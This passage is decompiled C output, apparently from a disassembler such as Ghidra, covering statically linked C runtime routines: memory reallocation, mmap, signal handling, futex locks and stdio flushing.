          *(byte *)(uVar10 - 3) = (*(byte *)(uVar10 - 3) & 0x1f) + cVar11;
          return uVar10;
        }
      }
    }
    else {
      uVar6 = param_2 + 3 >> 4;
      if (param_2 + 3 < 0xa0) {
        iVar3 = (int)uVar6 + 1;
      }
      else {
        uVar6 = uVar6 + 1;
        uVar12 = (uint)(uVar6 >> 2) & 0x3fffffff | (uint)(uVar6 >> 1) & 0x7fffffff;
        uVar12 = uVar12 | uVar12 >> 2;
        uVar12 = uVar12 | uVar12 >> 4;
        uVar12 = uVar12 | uVar12 >> 8;
        iVar1 = (char)(&DAT_0040c440)[(~uVar12 & uVar12 + 1) * 0x76be629 >> 0x1b] * 4;
        iVar16 = iVar1 + -4;
        iVar3 = iVar1 + -3;
        if (*(ushort *)(&DAT_0040c280 + (long)iVar3 * 2) < uVar6) {
          iVar3 = iVar1 + -1;
          iVar16 = iVar1 + -2;
        }
        iVar3 = iVar3 + (uint)(*(ushort *)(&DAT_0040c280 + (long)iVar16 * 2) < uVar6);
      }
      if ((int)(uint)bVar8 <= iVar3) {
        cVar11 = '\0';
        iVar3 = (int)uVar5 - (int)param_2;
        if (iVar3 != 0) {
          pcVar2[-iVar3] = '\0';
          if (iVar3 < 5) {
            cVar11 = (char)iVar3 * ' ';
          }
          else {
            *(int *)(pcVar2 + -4) = iVar3;
            cVar11 = -0x60;
            pcVar2[-5] = '\0';
          }
        }
        *(byte *)(param_1 - 3) = (*(byte *)(param_1 - 3) & 0x1f) + cVar11;
        return param_1;
      }
    }
    uVar6 = FUN_004083d0(param_2);
    if (uVar6 != 0) {
      uVar10 = (long)(pcVar2 + -uVar10) - param_1;
      if (uVar10 <= param_2) {
        param_2 = uVar10;
      }
      FUN_0040986d(uVar6,param_1,param_2);
      FUN_004073b0(param_1);
    }
    return uVar6;
  }
  do {
  } while( true );
}

// ---- FUN_0040b180 @ 0040b180 ----

undefined8 FUN_0040b180(undefined8 param_1,undefined8 param_2,ulong param_3,uint param_4)

{
  long lVar1;
  undefined8 uVar2;
  undefined4 *puVar3;
  long in_FS_OFFSET;
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_3 < 0x7fffffffffffffff) {
    if ((param_4 & 2) != 0) {
      FUN_00408ac0();
    }
    syscall();
    uVar2 = FUN_00406ca0(0x19,param_2,param_3);
  }
  else {
    puVar3 = (undefined4 *)FUN_004069c0();
    *puVar3 = 0xc;
    uVar2 = 0xffffffffffffffff;
  }
  if (lVar1 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar2;
  }
  FUN_004069b0();
}

// ---- FUN_0040b260 @ 0040b260 ----
void FUN_0040b260(int param_1)

{
  long lVar1;
  char cVar2;
  long *in_FS_OFFSET;
  
  if (param_1 != 0) {
    FUN_00409a50(&DAT_0040e724);
    return;
  }
  lVar1 = *in_FS_OFFSET;
  syscall();
  *(undefined8 *)(lVar1 + 0x98) = 0;
  *(undefined4 *)(lVar1 + 0x30) = 0xda;
  cVar2 = DAT_0040e103;
  _DAT_0040e710 = 0;
  *(undefined8 *)(lVar1 + 0x90) = 0;
  _DAT_0040e104 = 0;
  *(long *)(lVar1 + 0x10) = lVar1;
  *(long *)(lVar1 + 0x18) = lVar1;
  if (cVar2 == '\0') {
    FUN_00409a50(&DAT_0040e724);
    FUN_00409110(1);
    return;
  }
  DAT_0040e103 = 0xff;
  FUN_00409a50(&DAT_0040e724);
  FUN_00409110(1);
  return;
}

// ---- FUN_0040b320 @ 0040b320 ----

void FUN_0040b320(void)

{
  long in_FS_OFFSET;
  undefined1 auStack_a8 [136];
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_00409460(auStack_a8);
  FUN_00409970(&DAT_0040e724);
  syscall();
  FUN_0040b260(0x39);
  FUN_004094a0(auStack_a8);
  FUN_00406ca0(0x39);
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004069b0();
}

// ---- FUN_0040b3a0 @ 0040b3a0 ----
void FUN_0040b3a0(int param_1,ulong *param_2,long param_3)

{
  long in_FS_OFFSET;
  undefined1 local_50 [8];
  undefined8 local_48;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_2 == (ulong *)0x0) {
    if (param_3 == 0) {
      syscall();
      goto LAB_0040b4c3;
    }
  }
  else {
    if (1 < *param_2) {
      LOCK();
      *(ulong *)(&DAT_0040e718 + ((ulong)(long)(param_1 + -1) >> 6) * 8) =
           *(ulong *)(&DAT_0040e718 + ((ulong)(long)(param_1 + -1) >> 6) * 8) |
           1L << ((byte)(param_1 + -1) & 0x3f);
      UNLOCK();
      if ((DAT_0040e101 == '\0') && (DAT_0040e720 == 0)) {
        local_48 = 0x300000000;
        syscall();
        DAT_0040e720 = 1;
      }
      if ((param_2[0x11] & 0x10000000) == 0) {
        DAT_0040e714 = 1;
        LOCK();
        UNLOCK();
      }
    }
    FUN_0040986d(local_50,param_2 + 1,8);
    if (param_3 == 0) {
      syscall();
      goto LAB_0040b4c3;
    }
  }
  syscall();
LAB_0040b4c3:
  FUN_00406ca0(0xd);
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004069b0();
}

// ---- FUN_0040b580 @ 0040b580 ----

ulong FUN_0040b580(int param_1,undefined8 param_2,undefined8 param_3)

{
  uint uVar1;
  ulong uVar2;
  undefined4 *puVar3;
  long in_FS_OFFSET;
  undefined1 local_28 [8];
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  if ((param_1 - 0x20U < 3) || (0x3f < param_1 - 1U)) {
    puVar3 = (undefined4 *)FUN_004069c0();
    uVar2 = 0xffffffff;
    *puVar3 = 0x16;
  }
  else {
    if (param_1 != 6) {
      if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
        uVar2 = FUN_0040b3a0();
        return uVar2;
      }
      goto LAB_0040b65a;
    }
    FUN_00409460(local_28);
    FUN_00409970(&DAT_0040e724);
    uVar1 = FUN_0040b3a0(6,param_2,param_3);
    uVar2 = (ulong)uVar1;
    FUN_00409a50(&DAT_0040e724);
    FUN_004094a0(local_28);
  }
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar2;
  }
LAB_0040b65a:
  FUN_004069b0();
}

// ---- FUN_0040b670 @ 0040b670 ----

ulong FUN_0040b670(long param_1)

{
  int iVar1;
  long lVar2;
  ulong uVar3;
  long in_FS_OFFSET;
  byte local_11;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_0040baf0();
  if (iVar1 == 0) {
    lVar2 = (**(code **)(param_1 + 0x40))(param_1,&local_11,1);
    if (lVar2 == 1) {
      uVar3 = (ulong)local_11;
      goto LAB_0040b6ae;
    }
  }
  uVar3 = 0xffffffff;
LAB_0040b6ae:
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar3;
  }
  FUN_004069b0();
}

// ---- FUN_0040b6e0 @ 0040b6e0 ----
long FUN_0040b6e0(undefined8 param_1,int param_2,undefined4 param_3,long *param_4,int param_5)

{
  int iVar1;
  long lVar2;
  long *plVar3;
  long in_FS_OFFSET;
  long lVar4;
  long local_48;
  long lStack_40;
  long local_30;
  
  plVar3 = &local_48;
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_4 == (long *)0x0) {
    plVar3 = (long *)0x0;
LAB_0040b762:
    iVar1 = thunk_FUN_00409aa0(0xca,param_1,(ulong)(param_5 != 0) << 7,(long)param_2,plVar3,0,0);
    if (iVar1 == -0x26) {
      iVar1 = thunk_FUN_00409aa0(0xca,param_1,0,(long)param_2,plVar3,0,0);
    }
    if (iVar1 == -4) {
      lVar2 = (ulong)(DAT_0040e714 != 0) << 2;
      goto LAB_0040b7ae;
    }
    if (iVar1 != -0x6e) {
      lVar2 = 0;
      if (iVar1 == -0x7d) {
        lVar2 = 0x7d;
      }
      goto LAB_0040b7ae;
    }
  }
  else {
    if ((999999999 < (ulong)param_4[1]) || (iVar1 = FUN_00409cc0(param_3,&local_48), iVar1 != 0)) {
      lVar2 = 0x16;
      goto LAB_0040b7ae;
    }
    lVar4 = *param_4 - local_48;
    lStack_40 = param_4[1] - lStack_40;
    lVar2 = lVar4;
    if (lStack_40 < 0) {
      lVar2 = lVar4 + _DAT_0040c460;
      lStack_40 = lStack_40 + _UNK_0040c468;
      lVar4 = (*param_4 - local_48) + -1;
    }
    local_48 = lVar2;
    if (-1 < lVar4) goto LAB_0040b762;
  }
  lVar2 = 0x6e;
LAB_0040b7ae:
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return lVar2;
  }
  FUN_004069b0();
}

// ---- FUN_0040b870 @ 0040b870 ----

undefined4
FUN_0040b870(undefined8 param_1,undefined4 param_2,undefined4 param_3,undefined8 param_4,
            undefined4 param_5)

{
  undefined4 uVar1;
  long in_FS_OFFSET;
  undefined4 local_34;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_0040b9a0(1,&local_34);
  uVar1 = FUN_0040b6e0(param_1,param_2,param_3,param_4,param_5);
  FUN_0040b9a0(local_34,0);
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar1;
  }
  FUN_004069b0();
}

// ---- FUN_0040b8f0 @ 0040b8f0 ----

void FUN_0040b8f0(uint *param_1,undefined8 param_2)

{
  uint uVar1;
  int iVar2;
  ulong uVar3;
  
  iVar2 = FUN_0040b980();
  if (iVar2 == 0x10) {
    iVar2 = 100;
    do {
      if ((*param_1 == 0) || (param_1[1] != 0)) break;
      iVar2 = iVar2 + -1;
    } while (iVar2 != 0);
    do {
      do {
        iVar2 = FUN_0040b980(param_1);
        if (iVar2 != 0x10) {
          return;
        }
        uVar1 = *param_1;
      } while (uVar1 == 0);
      LOCK();
      param_1[1] = param_1[1] + 1;
      UNLOCK();
      LOCK();
      if (uVar1 == *param_1) {
        *param_1 = uVar1 | 0x80000000;
      }
      UNLOCK();
      uVar3 = FUN_0040b870(param_1,uVar1 | 0x80000000,0,param_2,param_1[2] ^ 0x80);
      LOCK();
      param_1[1] = param_1[1] - 1;
      UNLOCK();
    } while ((uVar3 & 0xfffffffb) == 0);
  }
  return;
}

// ---- FUN_0040b980 @ 0040b980 ----

long FUN_0040b980(int *param_1)

{
  int iVar1;
  
  LOCK();
  iVar1 = *param_1;
  if (iVar1 == 0) {
    *param_1 = 0x7fffffff;
    iVar1 = 0;
  }
  UNLOCK();
  return (ulong)(iVar1 != 0) << 4;
}

// ---- FUN_0040b9a0 @ 0040b9a0 ----

undefined8 FUN_0040b9a0(uint param_1,uint *param_2)

{
  long lVar1;
  undefined8 uVar2;
  long *in_FS_OFFSET;
  
  uVar2 = 0x16;
  if (param_1 < 3) {
    lVar1 = *in_FS_OFFSET;
    if (param_2 != (uint *)0x0) {
      *param_2 = (uint)*(byte *)(lVar1 + 0x40);
    }
    *(char *)(lVar1 + 0x40) = (char)param_1;
    uVar2 = 0;
  }
  return uVar2;
}

// ---- FUN_0040b9c9 @ 0040b9c9 ----

undefined8 FUN_0040b9c9(void)

{
  syscall();
  return 0x9e;
}

// ---- FUN_0040b9e0 @ 0040b9e0 ----

void FUN_0040b9e0(undefined8 param_1,undefined8 param_2)

{
  int iVar1;
  
  iVar1 = FUN_0040bb60(0,0,param_1,param_2);
  FUN_00406ca0((long)-iVar1);
  return;
}

// ---- FUN_0040ba10 @ 0040ba10 ----
undefined1  [16] FUN_0040ba10(long param_1,undefined8 param_2,long param_3)

{
  uint *puVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  ulong uVar6;
  long *in_FS_OFFSET;
  undefined1 auVar7 [16];
  undefined1 auVar8 [16];
  
  uVar2 = *(uint *)(*in_FS_OFFSET + 0x30);
  uVar4 = 0;
  if ((*(uint *)(param_1 + 0x8c) & 0xbfffffff) != uVar2) {
    puVar1 = (uint *)(param_1 + 0x8c);
    LOCK();
    uVar4 = *(uint *)(param_1 + 0x8c);
    if (uVar4 == 0) {
      *(uint *)(param_1 + 0x8c) = uVar2;
      uVar4 = 0;
    }
    UNLOCK();
    if (uVar4 != 0) {
      LOCK();
      uVar4 = *(uint *)(param_1 + 0x8c);
      if (uVar4 == 0) {
        *(uint *)(param_1 + 0x8c) = uVar2 | 0x40000000;
        uVar4 = 0;
      }
      UNLOCK();
      if (uVar4 != 0) {
        do {
          uVar5 = uVar4 | 0x40000000;
          uVar6 = (ulong)uVar5;
          if ((uVar4 & 0x40000000) == 0) {
            LOCK();
            uVar3 = *puVar1;
            if (uVar4 == uVar3) {
              *puVar1 = uVar5;
              uVar3 = uVar4;
            }
            UNLOCK();
            if (uVar3 == uVar4) goto LAB_0040baa8;
          }
          else {
LAB_0040baa8:
            uVar6 = (ulong)(int)uVar5;
            syscall();
          }
          LOCK();
          uVar4 = *puVar1;
          if (uVar4 == 0) {
            *puVar1 = uVar2 | 0x40000000;
            uVar4 = 0;
          }
          UNLOCK();
          if (uVar4 == 0) {
            auVar7._8_8_ = uVar6;
            auVar7._0_8_ = 1;
            return auVar7;
          }
        } while( true );
      }
    }
    uVar4 = 1;
    param_3 = param_1;
  }
  auVar8._4_4_ = 0;
  auVar8._0_4_ = uVar4;
  auVar8._8_8_ = param_3;
  return auVar8;
}

// ---- FUN_0040baf0 @ 0040baf0 ----

int FUN_0040baf0(uint *param_1)

{
  uint uVar1;
  
  param_1[0x22] = param_1[0x22] - 1 | param_1[0x22];
  if (*(long *)(param_1 + 10) != *(long *)(param_1 + 0xe)) {
    (**(code **)(param_1 + 0x12))(param_1,0,0);
  }
  uVar1 = *param_1;
  param_1[0xe] = 0;
  param_1[0xf] = 0;
  *(undefined1 (*) [16])(param_1 + 8) = (undefined1  [16])0x0;
  if ((uVar1 & 4) == 0) {
    *(long *)(param_1 + 2) = *(long *)(param_1 + 0x18) + *(long *)(param_1 + 0x16);
    *(long *)(param_1 + 4) = *(long *)(param_1 + 0x18) + *(long *)(param_1 + 0x16);
    return -(uVar1 >> 4 & 1);
  }
  *param_1 = uVar1 | 0x20;
  return -1;
}

// ---- FUN_0040bb60 @ 0040bb60 ----

undefined1  [16] FUN_0040bb60(int param_1,int param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  undefined8 extraout_RDX;
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  undefined1 auVar4 [16];
  undefined8 uVar5;
  
  if (param_1 == 3) {
    auVar4._8_8_ = param_3;
    auVar4._0_8_ = 0x16;
    return auVar4;
  }
  if (param_1 != 0 || param_2 != 0) {
    uVar5 = 0;
    iVar1 = thunk_FUN_00409aa0(0xe6,(long)param_1,(long)param_2,param_3,param_4,0);
    auVar2._0_4_ = -iVar1;
    auVar2._4_4_ = 0;
    auVar2._8_8_ = uVar5;
    return auVar2;
  }
  iVar1 = thunk_FUN_00409aa0(0x23,param_3,param_4,0,0,0,0);
  auVar3._0_4_ = -iVar1;
  auVar3._4_4_ = 0;
  auVar3._8_8_ = extraout_RDX;
  return auVar3;
}

// ---- FUN_0040bbe0 @ 0040bbe0 ----

void FUN_0040bbe0(long param_1)

{
  if (param_1 == 0) {
    return;
  }
  if (-1 < *(int *)(param_1 + 0x8c)) {
    FUN_0040ba10();
  }
  if (*(long *)(param_1 + 0x28) != *(long *)(param_1 + 0x38)) {
    (**(code **)(param_1 + 0x48))(param_1,0,0);
  }
  if (*(long *)(param_1 + 8) != *(long *)(param_1 + 0x10)) {
    (**(code **)(param_1 + 0x50))(param_1,*(long *)(param_1 + 8) - *(long *)(param_1 + 0x10),1);
    return;
  }
  return;
}

// ---- FUN_0040bc50 @ 0040bc50 ----

void FUN_0040bc50(void)

{
  long lVar1;
  long *plVar2;
  
  plVar2 = (long *)FUN_0040bcb0();
  for (lVar1 = *plVar2; lVar1 != 0; lVar1 = *(long *)(lVar1 + 0x70)) {
    FUN_0040bbe0(lVar1);
  }
  FUN_0040bbe0(DAT_0040e728);
  FUN_0040bbe0(DAT_0040e728);
  FUN_0040bbe0(DAT_0040e728);
  return;
}

// ---- FUN_0040bcb0 @ 0040bcb0 ----

undefined * FUN_0040bcb0(void)

{
  FUN_00409970(&DAT_0040e730);
  return &DAT_0040e738;
}

// ---- FUN_0040bcd0 @ 0040bcd0 ----

undefined8 FUN_0040bcd0(void)

{
  undefined8 in_RAX;
  
  return in_RAX;
}
